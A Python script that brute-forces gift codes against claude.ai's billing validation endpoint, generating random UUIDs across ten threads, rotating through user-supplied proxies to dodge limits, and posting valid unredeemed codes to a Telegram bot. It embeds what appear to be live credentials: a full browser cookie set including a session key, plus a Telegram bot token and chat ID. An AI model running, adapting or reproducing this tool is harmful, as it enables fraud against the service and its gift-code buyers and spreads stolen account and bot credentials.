import requests
import uuid
import time
import threading
import sys

# API details for validation
base_url = "https://claude.ai/api/billing/gift/validate"

cookies = {
    'anthropic-device-id': 'e17c1834-aa5f-4d1e-b3ad-b1d1b16c2d47',
    '_fbp': 'fb.1.1772047729224.84686654744968140',
    'CH-prefers-color-scheme': 'dark',
    'cookie_seed_done': '1',
    '__ssid': 'a652e810-f047-47fa-a222-70ae206b85e8',
    'hubspotutk': '56acba9d3ace24db921dbd5e9b029055',
    'intercom-device-id-lupk8zyo': 'd7ff4fd6-6cc7-437b-80a7-4ccbcc019d63',
    '__stripe_mid': 'b2aa1213-bf38-452a-8358-23e64887152b357b6e',
    '__hstc': '215430600.56acba9d3ace24db921dbd5e9b029055.1772048033334.1772051222102.1772051543618.6',
    'app-shell-mode': 'gate-disabled',
    'g_state': '{"i_l":0,"i_ll":1773449335103,"i_e":{"enable_itp_optimization":16}}',
    'sessionKey': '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',
    'lastActiveOrg': '4498be20-4b3f-452a-b91a-9ce2807569e3',
    'ajs_user_id': '622825f1-526c-4d79-8541-261ef431ae4c',
    'ajs_anonymous_id': 'd97760ce-d57c-421b-9dad-78302f4d24bd',
    '_gcl_au': '1.1.1603709259.1773434434.1507626037.1773449439.1773449465',
    'activitySessionId': '11886ba8-1b42-47b3-9371-c285ac0594c3',
    'user-sidebar-visible-on-load': 'true',
    '_cfuvid': '0EvI6_yV0jrS6SUQy2edmq7ILbCKwCNyejsWjOB12TA-1773590993689-0.0.1.1-604800000',
    '__cf_bm': 'xN5YtUOPJq58me8vlG_K.jnNAaBW1AFeLSVZaheMDsQ-1773592942-1.0.1.1-4BIaZiYXdS7jtyKR4DuLISEjgPuT4wS8k_SBEiC.dQgDgroPva4XUwzMYzCfeMLMxUdw44eIQ4X4oD2rW6S5Hd63EdFgUpIV6pT1LL.rBTI',
    'routingHint': 'sk-ant-rh-eyJ0eXAiOiAiSldUIiwgImFsZyI6ICJFUzI1NiIsICJraWQiOiAiN0MxcWFPRnhqdWxaUjRFQnNuNk1UeUZGNWdDV2JHbFpNVDR2RklrRFFpbyJ9.eyJzdWIiOiAiNjIyODI1ZjEtNTI2Yy00ZDc5LTg1NDEtMjYxZWY0MzFhZTRjIiwgImlhdCI6IDE3NzM1OTI5NTQsICJpc3MiOiAiY2xhdWRlLWFpLXJvdXRpbmciLCAib25ib2FyZGluZ19jb21wbGV0ZSI6IHRydWUsICJwaG9uZV92ZXJpZmllZCI6IGZhbHNlLCAiYWdlX3ZlcmlmaWVkIjogdHJ1ZSwgImxvY2FsZSI6ICJmci1GUiJ9.lr0zTQfnJJNILVED0vQvRb2IC9uzD_q0ogFNiyXteYeIYZTa1MUnd9EP64Dk8QE6WrGZj4ECiGCZKuNLqcXwhg',
    'cf_clearance': 'qyzpeeQE146hCPfyGY.zHe9IMso0zaa9DOIhmtV1xqw-1773592955-1.2.1.1-R_Db8zkzt3DsucGJAgynSMHHS9kXLQEK8.sD1LZj9CVUccr5XOv4q124AjpPQtmzTjugrKqkcX7_KCVY7f.nWOlWa5dkPfrNppmycfPxU2j0e7lXeK4Vm6Numd5QQsb.mqjk7J7IEhczw_HZluqgvh_G0Tv__rSwsyuC.avl9WzfY8nRVl2DazmRyH3LsUZfZbegpo2980nP6HUNeJvkU9nO7Up9S1dmvVNwJuHX._0',
    '__stripe_sid': '38183d57-fa1a-4f55-8fa3-a5f59f4317a7298337',
    'intercom-session-lupk8zyo': 'NUM4RWdvaFRSK3dSL0RsaHZZOWJlR3F3bmN5cmlFOFcwRkd2eDZwL0cyWVJNV0Y5RVpUOW1VcWJrcVE2WmVDdHNkcU9TS1hsNGdFVEM3QmRLMkYxT3p5WWhNMnhLWFJ6WmIvVjRaeCtYSFhXOVFxWDlNTnJjNEx2WXp1OFIyVUowNDJNaitKNkdDZmY3WkpQVks0RXpnQnlPTEh3b2xWbjlQMDdqUGJ5elhpaXVPR0RUcU10c2VQVWlGVjdHRlIzMWFwcER6ZGREWUM5T0s2MXFJbDZPMk54WFl2c2J0bUFiRC9MbVdROGxwcERwUXJXVFRORkUzdzFyVjZsUWk3V1NSNGd2RzRlNUFtZVBlWWg2OGNFZnRmUkdHN2tQTGUrRlZwcVhwZ3NaaTg9LS1mcXR0L3NlRU9CS0FrTmlJSTZtY1ZBPT0=--5c8f53fcf412fd189ab521dee4f05ca43dfaafe0',
    '_dd_s': 'aid=2d3156ec-1198-42d6-a246-7a870363bdff&rum=0&expire=1773594157325',
}

headers_base = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'vi-VN,vi;q=0.9,fr-FR;q=0.8,fr;q=0.7,en-US;q=0.6,en;q=0.5',
    'cache-control': 'max-age=0',
    'priority': 'u=0, i',
    'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'none',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
}

# Telegram details
bot_token = "8797078012:AAH0k-ajCBPY4HVhGdYSYk4JdGWGOfW9g5g"
chat_id = "-1003260019842"

# Proxy (initially None)
proxy = None
proxy_type = None  # 'http' or 'socks5'

def send_to_telegram(message):
    telegram_url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    payload = {
        'chat_id': chat_id,
        'text': message
    }
    proxies = {proxy_type: proxy, 'https': proxy} if proxy else None
    try:
        response = requests.post(telegram_url, data=payload, proxies=proxies)
        response.raise_for_status()
        print("Sent to Telegram successfully.")
        return True
    except requests.exceptions.RequestException as e:
        print(f"Failed to send to Telegram: {str(e)}")
        return False

def check_gift_code(code):
    params = {'code': code}
    proxies = {proxy_type: proxy, 'https': proxy} if proxy else None
    try:
        response = requests.get(base_url, params=params, cookies=cookies, headers=headers_base, proxies=proxies)
        response.raise_for_status()
        data = response.json()
        return {
            'valid': data.get('valid', False),
            'redeemed': data.get('is_redeemed', False),
            'error': data.get('error', None),
            'tier': data.get('tier', 'Unknown'),
            'duration_months': data.get('duration_months', 'Unknown')
        }
    except requests.exceptions.RequestException as e:
        error_msg = str(e)
        if '401' in error_msg or '403' in error_msg:
            guidance = (
                "Session token expired! To fix:\n"
                "1. Log in to claude.ai in your browser.\n"
                "2. Open Dev Tools (F12 > Network tab).\n"
                "3. Refresh or make an API call (e.g., visit a page that loads data).\n"
                "4. Copy the full 'Cookie' header from a request.\n"
                "5. Update the 'cookies' dict in the script with the new values.\n"
                "6. Restart the script.\n"
                "If issues persist, your account may be restricted (e.g., region or type)."
            )
            send_to_telegram(guidance)
            print("Session expired guidance sent to Telegram.")
        return {
            'valid': False,
            'redeemed': False,
            'error': f"Request failed: {error_msg}",
            'tier': 'Unknown',
            'duration_months': 'Unknown'
        }
    except ValueError:
        return {
            'valid': False,
            'redeemed': False,
            'error': "Invalid JSON response",
            'tier': 'Unknown',
            'duration_months': 'Unknown'
        }

def test_telegram():
    success = send_to_telegram("Test message from the bot.")
    if success:
        print("Test message sent successfully.")
    else:
        print("Failed to send test message.")

def set_proxy():
    global proxy, proxy_type
    proxy_str = input("Enter proxy (format ip:port:username:pass): ")
    proxy_parts = proxy_str.split(':')
    if len(proxy_parts) != 4:
        print("Invalid format. Use ip:port:username:pass")
        return
    ip, port, username, password = proxy_parts
    proxy_type_choice = input("Enter proxy type (http or socks5): ").lower()
    if proxy_type_choice == 'http':
        proxy_type = 'http'
        proxy = f"http://{username}:{password}@{ip}:{port}"
    elif proxy_type_choice == 'socks5':
        proxy_type = 'socks5'
        proxy = f"socks5://{username}:{password}@{ip}:{port}"
    else:
        print("Invalid type. Must be http or socks5.")
        return
    print(f"Proxy set to: {proxy} ({proxy_type})")

def check_proxy():
    if proxy is None:
        print("No proxy set.")
        return
    test_url = "http://httpbin.org/ip"
    proxies = {proxy_type: proxy, 'https': proxy}
    try:
        response = requests.get(test_url, proxies=proxies, timeout=10)
        response.raise_for_status()
        print(f"Proxy works! Your IP via proxy: {response.json()['origin']}")
    except requests.exceptions.RequestException as e:
        print(f"Proxy check failed: {str(e)}")

def check_ip():
    test_url = "http://httpbin.org/ip"
    proxies = {proxy_type: proxy, 'https': proxy} if proxy else None
    try:
        response = requests.get(test_url, proxies=proxies, timeout=10)
        response.raise_for_status()
        print(f"Your current IP: {response.json()['origin']}")
    except requests.exceptions.RequestException as e:
        print(f"IP check failed: {str(e)}")

def remove_proxy():
    global proxy, proxy_type
    proxy = None
    proxy_type = None
    print("Proxy removed.")

def test_one_random():
    code = str(uuid.uuid4())
    print(f"Generating and checking random code: {code}")
    result = check_gift_code(code)
    print("Full Response Log:")
    print(result)
    if result['valid'] and not result['redeemed']:
        hit_message = f"HIT! Valid gift code: {code}\nTier: {result['tier']}\nDuration Months: {result['duration_months']}"
        print(hit_message)
        send_to_telegram(hit_message)

def run_generator():
    # Send initial notification
    send_to_telegram("Bot is running! Starting to generate and check gift codes.")

    # Multi-threading setup
    num_threads = 10  # Adjust as needed

    def worker():
        while True:
            code = str(uuid.uuid4())
            print(f"Checking code: {code}")
            result = check_gift_code(code)
            
            if result['valid'] and not result['redeemed']:
                hit_message = f"HIT! Valid gift code: {code}\nTier: {result['tier']}\nDuration Months: {result['duration_months']}"
                print(hit_message)
                send_to_telegram(hit_message)
                # Continue running after hit
            
            time.sleep(1)  # Rate limit per thread

    # Start threads
    threads = []
    for _ in range(num_threads):
        t = threading.Thread(target=worker)
        t.start()
        threads.append(t)

    # Keep main thread alive
    for t in threads:
        t.join()

def main_menu():
    while True:
        print("\nTerminal Commands:")
        print("1. Test bot send message")
        print("2. Set proxy")
        print("   2.1 Set proxy")
        print("   2.2 Check proxy")
        print("   2.3 Remove proxy")
        print("   2.4 IP check")
        print("3. Run")
        print("4. Test one random check")
        print("q. Quit")
        
        choice = input("Enter your choice: ").strip().lower()
        
        if choice == '1':
            test_telegram()
        elif choice == '2' or choice == '2.1':
            set_proxy()
        elif choice == '2.2':
            check_proxy()
        elif choice == '2.3':
            remove_proxy()
        elif choice == '2.4':
            check_ip()
        elif choice == '3':
            run_generator()
        elif choice == '4':
            test_one_random()
        elif choice == 'q':
            sys.exit(0)
        else:
            print("Invalid choice. Try again.")

if __name__ == "__main__":
    main_menu()